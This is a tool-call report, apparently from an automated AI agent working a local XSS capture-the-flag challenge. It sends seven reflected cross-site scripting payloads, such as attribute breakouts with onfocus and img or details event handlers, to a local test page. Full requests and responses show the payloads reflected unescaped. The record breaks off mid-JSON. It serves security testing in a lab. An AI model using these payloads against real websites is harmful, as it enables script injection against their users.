# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MroGtqwH25ZNjSOlZsn7kkxnXt
- **Identifier**: matrix2

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 4
delay-seconds: 0
exclude-size: 880-945
form: {}
fuzztag: true
https: auto
identifier: matrix2
max-body-size: 1400
max-requests: 100
method: GET
query:
    name: '{{params(x)}}'
redirect-times: 3
regexp-match: Congratulations|FLAG\{|flag
runtime_id: 21f04957-7429-42cb-a0fe-42008115a76e
timeout: 10
url: http://127.0.0.1:32970/page
variables:
    x:
        - '" autofocus onfocus=alert(''XSS'') x="'
        - '" onfocus=alert(''XSS'') autofocus="'
        - '" autofocus onfocus=alert(String.fromCharCode(88,83,83)) x="'
        - '"><img src=x onerror=alert(String.fromCharCode(88,83,83))>'
        - '"><details open ontoggle=alert(''XSS'')>'
        - '"><video src=x onerror=alert(''XSS'')>'
        - '"><img src=1 onerror=alert(''XSS'')>'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 5,
  "items": [
    {
      "artifact_error": null,
      "body_size": 931,
      "duration_ms": 214,
      "filter_reason": "excluded-size",
      "filtered": true,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%22+autofocus+onfocus%3Dalert%28%27XSS%27%29+x%3D%22",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Congratulations|FLAG\\{|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%22+autofocus+onfocus%3Dalert%28%27XSS%27%29+x%3D%22 HTTP/1.1\r\nHost: 127.0.0.1:32970\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 232,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:39:14 GMT\r\nContent-Length: 931\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\" autofocus onfocus=alert('XSS') x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-1542268862.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:39:14 GMT\r\nContent-Length: 931\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\" autofocus onfocus=alert('XSS') x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1086,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32970/page?name=%22+autofocus+onfocus%3Dalert%28%27XSS%27%29+x%3D%22"
    },
    {
      "artifact_error": null,
      "body_size": 929,
      "duration_ms": 201,
      "filter_reason": "excluded-size",
      "filtered": true,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%22+onfocus%3Dalert%28%27XSS%27%29+autofocus%3D%22",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Congratulations|FLAG\\{|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%22+onfocus%3Dalert%28%27XSS%27%29+autofocus%3D%22 HTTP/1.1\r\nHost: 127.0.0.1:32970\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 230,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:39:14 GMT\r\nContent-Length: 929\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\" onfocus=alert('XSS') autofocus=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-1092237771.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:39:14 GMT\r\nContent-Length: 929\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\" onfocus=alert('XSS') autofocus=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1084,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32970/page?name=%22+onfocus%3Dalert%28%27XSS%27%29+autofocus%3D%22"
    },
    {
      "artifact_error": null,
      "body_size": 955,
      "duration_ms": 232,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%22+autofocus+onfocus%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29+x%3D%22",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Congratulations|FLAG\\{|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%22+autofocus+onfocus%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29+x%3D%22 HTTP/1.1\r\nHost: 127.0.0.1:32970\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 260,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:39:14 GMT\r\nContent-Length: 955\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\" autofocus onfocus=alert(String.fromCharCode(88,83,83)) x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-2360962639.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:39:14 GMT\r\nContent-Length: 955\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\" autofocus onfocus=alert(String.fromCharCode(88,83,83)) x=\"\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1110,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32970/page?name=%22+autofocus+onfocus%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29+x%3D%22"
    },
    {
      "artifact_error": null,
      "body_size": 953,
      "duration_ms": 208,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Congratulations|FLAG\\{|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29%3E HTTP/1.1\r\nHost: 127.0.0.1:32970\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 262,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:39:14 GMT\r\nContent-Length: 953\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"\u003e\u003cimg src=x onerror=alert(String.fromCharCode(88,83,83))\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-2864173564.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:39:14 GMT\r\nContent-Length: 953\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"\u003e\u003cimg src=x onerror=alert(String.fromCharCode(88,83,83))\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1108,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32970/page?name=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29%3E"
    },
    {
      "artifact_error": null,
      "body_size": 933,
      "duration_ms": 186,
      "filter_reason": "excluded-size",
      "filtered": true,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%22%3E%3Cdetails+open+ontoggle%3Dalert%28%27XSS%27%29%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Congratulations|FLAG\\{|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%22%3E%3Cdetails+open+ontoggle%3Dalert%28%27XSS%27%29%3E HTTP/1.1\r\nHost: 127.0.0.1:32970\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 236,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:39:14 GMT\r\nContent-Length: 933\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"\u003e\u003cdetails open ontoggle=alert('XSS')\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-1636371931.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:39:14 GMT\r\nContent-Length: 933\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"\u003e\u003cdetails open ontoggle=alert('XSS')\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1088,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32970/page?name=%22%3E%3Cdetails+open+ontoggle%3Dalert%28%27XSS%27%29%3E"
    },
    {
      "artifact_error": null,
      "body_size": 931,
      "duration_ms": 201,
      "filter_reason": "excluded-size",
      "filtered": true,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%22%3E%3Cvideo+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Congratulations|FLAG\\{|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%22%3E%3Cvideo+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E HTTP/1.1\r\nHost: 127.0.0.1:32970\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 236,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:39:14 GMT\r\nContent-Length: 931\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"\u003e\u003cvideo src=x onerror=alert('XSS')\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-1254355383.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:39:14 GMT\r\nContent-Length: 931\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"\u003e\u003cvideo src=x onerror=alert('XSS')\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1086,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32970/page?name=%22%3E%3Cvideo+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E"
    },
    {
      "artifact_error": null,
      "body_size": 929,
      "duration_ms": 191,
      "filter_reason": "excluded-size",
      "filtered": true,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%22%3E%3Cimg+src%3D1+onerror%3Dalert%28%27XSS%27%29%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Congratulations|FLAG\\{|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%22%3E%3Cimg+src%3D1+onerror%3Dalert%28%27XSS%27%29%3E HTTP/1.1\r\nHost: 127.0.0.1:32970\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 234,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:39:14 GMT\r\nContent-Length: 929\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"\u003e\u003cimg src=1 onerror=alert('XSS')\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-111669994.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Tue, 01 Dec 2026 09:39:14 GMT\r\nContent-Length: 929\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss3.css\"\u003e\n            \u003ctitle\u003eDalgona - Circle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_circle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"\"\u003e\u003cimg src=1 onerror=alert('XSS')\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1084,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32970/page?name=%22%3E%3Cimg+src%3D1+onerror%3Dalert%28%27XSS%27%29%3E"
    }
  ],
  "mode": "multi",
